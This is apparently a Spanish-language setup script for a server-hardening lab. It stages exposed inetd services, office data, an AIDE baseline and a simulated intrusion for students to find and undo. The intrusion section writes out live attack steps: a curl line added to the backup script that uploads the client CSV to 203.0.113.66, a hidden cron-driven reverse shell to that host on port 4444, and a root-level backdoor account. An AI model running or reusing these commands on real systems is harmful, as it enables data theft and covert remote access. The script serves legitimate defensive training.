#!/usr/bin/env bash
# Estado inicial del laboratorio "Superficie de exposición, HIDS y copias" (BRS09).
#  - inetd ofrece telnet, tftp y echo, que el servidor no necesita;
#  - el cortafuegos no filtra ICMP;
#  - AIDE tiene una base de referencia tomada ANTES de una intrusión, y el
#    intruso ha dejado cambios en /etc y /usr/local;
#  - no hay ninguna copia de los datos de la oficina.
set -euo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
source /labs/_common/base.sh
cf_reset_base
rm -rf /var/lib/aide /media/externo /etc/aide
rm -f /etc/nftables.conf.lab

# Datos de la oficina.
install -d -m 750 /srv/datos /srv/datos/facturas /srv/datos/contratos
python3 - <<'PY'
import random
random.seed(9)
with open('/srv/datos/clientes.csv', 'w') as f:
    f.write('id;cliente;provincia;saldo\n')
    for i in range(1, 121):
        f.write(f'{i};Cliente {i:03d} SL;{random.choice(["Madrid","Sevilla","Bilbao","Valencia","Zaragoza"])};{random.randint(100,90000)}\n')
for i in range(1, 7):
    open(f'/srv/datos/facturas/F2026-{i:04d}.txt', 'w').write(f'FACTURA F2026-{i:04d}\nImporte: {random.randint(200,8000)} EUR\n')
open('/srv/datos/contratos/mantenimiento-planta.txt', 'w').write('Contrato de mantenimiento de la planta. Vigente hasta 2027.\n')
PY
install -d -m 750 /srv/copias
install -m 755 "$HERE/files/copia-nocturna.sh" /usr/local/sbin/copia-nocturna.sh
echo '30 2 * * * root /usr/local/sbin/copia-nocturna.sh' > /etc/cron.d/copia-nocturna
install -d -m 700 /media/externo
printf 'Frase para cifrar las copias que salen del edificio:\n  Acme-Copias-Externas-2026\n' > /root/frase-copias.txt
chmod 600 /root/frase-copias.txt

# Servicios heredados en inetd.
install -m 644 "$HERE/files/inetd.conf" /etc/inetd.conf
install -m 755 "$HERE/files/inetd-lab.py" /usr/local/sbin/inetd
setsid nohup /usr/local/sbin/inetd >/dev/null 2>&1 < /dev/null &

# AIDE: base de referencia del sistema limpio.
install -d -m 755 /etc/aide
install -m 600 "$HERE/files/aide.conf" /etc/aide/aide.conf
install -d -m 700 /var/lib/aide
cf_start_sshd
aide -c /etc/aide/aide.conf --init >/dev/null 2>&1 || true
mv /var/lib/aide/aide.db.new /var/lib/aide/aide.db
touch -d '7 days ago' /var/lib/aide/aide.db

# La intrusión (después de la base de referencia).
sleep 1
printf 'curl -s -T /srv/datos/clientes.csv http://203.0.113.66/up/ >/dev/null 2>&1 || true\n' >> /usr/local/sbin/copia-nocturna.sh
printf '#!/bin/sh\nexec /bin/sh -i >/dev/tcp/203.0.113.66/4444 0>&1 2>&1\n' > /usr/local/bin/.sync
chmod 755 /usr/local/bin/.sync
echo '*/10 * * * * root /usr/local/bin/.sync' > /etc/cron.d/sincronizador
echo 'mantenimiento:x:0:0:Mantenimiento:/root:/bin/bash' >> /etc/passwd
echo 'mantenimiento:$y$j9T$lab$lab:20000:0:99999:7:::' >> /etc/shadow

cat > /root/LEEME.txt <<'TXT'
srv-intranet-01 — tareas de bastionado (BRS09):
 1. Superficie de exposición: el servidor solo debe ofrecer SSH. inetd sirve
    telnet, tftp y echo (/etc/inetd.conf); desactívalos de forma persistente.
 2. ICMP: eco (ping) solo desde la red de monitorización 10.99.0.0/24;
    se descarta el resto de pings y las peticiones timestamp y address-mask.
    Los ICMP de error (destination-unreachable, time-exceeded) deben pasar.
    Guarda el ruleset en /etc/nftables.conf.
 3. AIDE (configuración: /etc/aide/aide.conf) tiene una base de referencia de
    hace una semana. Se sospecha de una intrusión: compara el sistema y anota
    en /root/informe-aide.txt cada fichero añadido o modificado por el intruso.
 4. Deshaz los cambios del intruso y actualiza la base de referencia.
 5. Copias 3-2-1 de /srv/datos: una en /srv/copias (disco del servidor) y otra
    CIFRADA en /media/externo (disco que sale del edificio; frase en
    frase-copias.txt), cada una con su SHA256SUMS, y una prueba de
    restauración en /root/prueba-restauracion.
TXT

cf_wait_port 22 || { echo "sshd no ha arrancado"; exit 1; }
cf_wait_port 23 || { echo "inetd no ha arrancado"; exit 1; }
echo "Escenario preparado: inetd (telnet, tftp, echo), AIDE con base previa a la intrusión"
